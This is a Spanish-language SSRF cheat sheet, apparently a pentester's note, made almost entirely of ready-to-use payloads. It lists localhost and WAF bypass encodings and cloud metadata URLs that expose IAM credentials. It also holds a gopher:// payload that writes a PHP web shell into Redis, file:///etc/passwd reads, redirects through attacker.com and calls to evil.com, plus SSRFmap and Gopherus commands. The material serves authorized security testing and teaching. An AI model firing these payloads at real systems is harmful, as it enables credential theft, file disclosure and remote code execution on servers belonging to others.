# Cheatsheet SSRF

**Categoría:** Server-Side Request Forgery

> [!tip]- Referencia rápida
> - Siempre probar representaciones alternativas de `127.0.0.1`: decimal, octal, hex, IPv6
> - AWS IMDSv2 requiere token previo vía PUT — IMDSv1 es accesible directamente
> - Redirect 302 desde servidor propio puede bypassear filtros de protocolo (`http` → `file://`)
> - El protocolo `gopher://` permite interactuar con casi cualquier servicio TCP interno
> - Buscar SSRF en parámetros de URL, webhooks, integraciones, importación de archivos y parsers de imágenes/PDF

## Bypass de localhost

| Técnica | Payload |
|---|---|
| IPv4 básico | `http://127.0.0.1:80` |
| IPv4 abreviado | `http://127.1:80` |
| Cero como localhost | `http://0` |
| IPv6 localhost | `http://[::]:80/` |
| IPv6 full | `http://[0000::1]:80/` |
| Decimal bypass (2130706433 = 127.0.0.1) | `http://2130706433/` |
| Octal bypass | `http://0177.0000.0000.0001` |
| Hexadecimal bypass | `http://0x7f000001/` |

## DNS rebinding y resolución

| Técnica | Payload |
|---|---|
| nip.io wildcard | `http://127.0.0.1.nip.io` |
| localtest.me (resuelve siempre a 127.0.0.1) | `http://localtest.me` |
| Spoofed collaborator (DNS record → 127.0.0.1) | `http://spoofed.burpcollaborator.net` |
| Unicode dots (fullwidth, algunos parsers no reconocen) | `http://127。0。0。1` |
| Enclosed alphanumeric | `http://①②⑦.⓪.⓪.⓪` |

> [!danger]- Cloud metadata endpoints
> **AWS IMDSv1 — credenciales IAM**
> ```
> http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE]
> ```
> **AWS — user-data**
> ```
> http://169.254.169.254/latest/user-data
> ```
> **AWS — hostname**
> ```
> http://169.254.169.254/latest/meta-data/hostname
> ```
> **Google Cloud** (requiere header `Metadata-Flavor: Google`)
> ```
> http://metadata.google.internal/computeMetadata/v1/
> ```
> **Azure** (requiere header `Metadata: true`)
> ```
> http://169.254.169.254/metadata/instance?api-version=2017-04-02
> ```
> **Digital Ocean**
> ```
> http://169.254.169.254/metadata/v1.json
> ```
> **Oracle Cloud**
> ```
> http://192.0.0.192/latest/meta-data/
> ```
> **Alibaba Cloud**
> ```
> http://100.100.100.200/latest/meta-data/
> ```

> [!bug]- Protocolos alternativos
> **file:// — lectura de archivos**
> ```
> file:///etc/passwd
> ```
> **dict:// — interacción TCP**
> ```
> dict://attacker:11111/
> ```
> **gopher:// — raw TCP (Redis RCE)** — requiere soporte de gopher en el servidor
> ```
> gopher://localhost:6379/_SET%20shell%20%22%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%3F%3E%22
> ```
> **sftp://**
> ```
> sftp://evil.com:11111/
> ```
> **ldap://**
> ```
> ldap://localhost:11211/%0astats%0aquit
> ```
> **file:// con bypass de extensión** — el `?` evita validaciones de extensión de archivo
> ```
> file:///etc/passwd%3F/
> ```

## Bypass de filtros de dominio

| Técnica | Payload |
|---|---|
| Credentials en URL | `https://{domain}@attacker.com` |
| Subdominio del atacante | `https://{domain}.attacker.com` |
| Fragment bypass | `https://attacker.com#{domain}` |
| Null byte | `https://attacker.com%00{domain}` |
| Backslash trick (WHATWG trata `\` como `/`, RFC3986 no) | `http://attacker.com\@{domain}` |
| Parameter pollution | `next={domain}&next=attacker.com` |

> [!example]- Bypass de WAF
> | WAF / Filtro | Técnica | Payload |
> |---|---|---|
> | Filtro IP 127.0.0.1 | Representación decimal | `http://2130706433/` |
> | Filtro IP 169.254.* | IPv6-mapped IPv4 | `http://[0:0:0:0:0:ffff:169.254.169.254]/` |
> | Filtro de protocolo | Redirect 302 a `file://` | `http://attacker.com/redirect` → `file:///etc/passwd` |
> | Filtro de dominio | DNS rebinding | `http://1ynrnhl.xip.io` (resuelve a 169.254.169.254) |
> | Validación URL | Backslash trick WHATWG | `http://attacker.com\@allowed-domain.com` |
> | Filtro regex | Enclosed alphanumeric Unicode | `http://ⒶⓉⓉⒶⒸⓀⒺⓇ.ⒸⓄⓂ` |

> [!danger]- Herramientas
> **SSRFmap** — framework de explotación SSRF automatizado con múltiples módulos
> ```bash
> python3 ssrfmap.py -r request.txt -p url -m readfiles
> ```
> **Gopherus** — genera payloads Gopher para Redis, MySQL, FastCGI, Memcache y SMTP
> ```bash
> python3 gopherus.py --exploit redis
> ```
> **Interactsh** — servidor de callbacks OOB para confirmar SSRF blind vía DNS/HTTP
> ```bash
> interactsh-client -v
> ```

---
**Contenido relacionado:**
- [[SSRF - Diccionario]]
- [[Open Redirect - Cheatsheet]]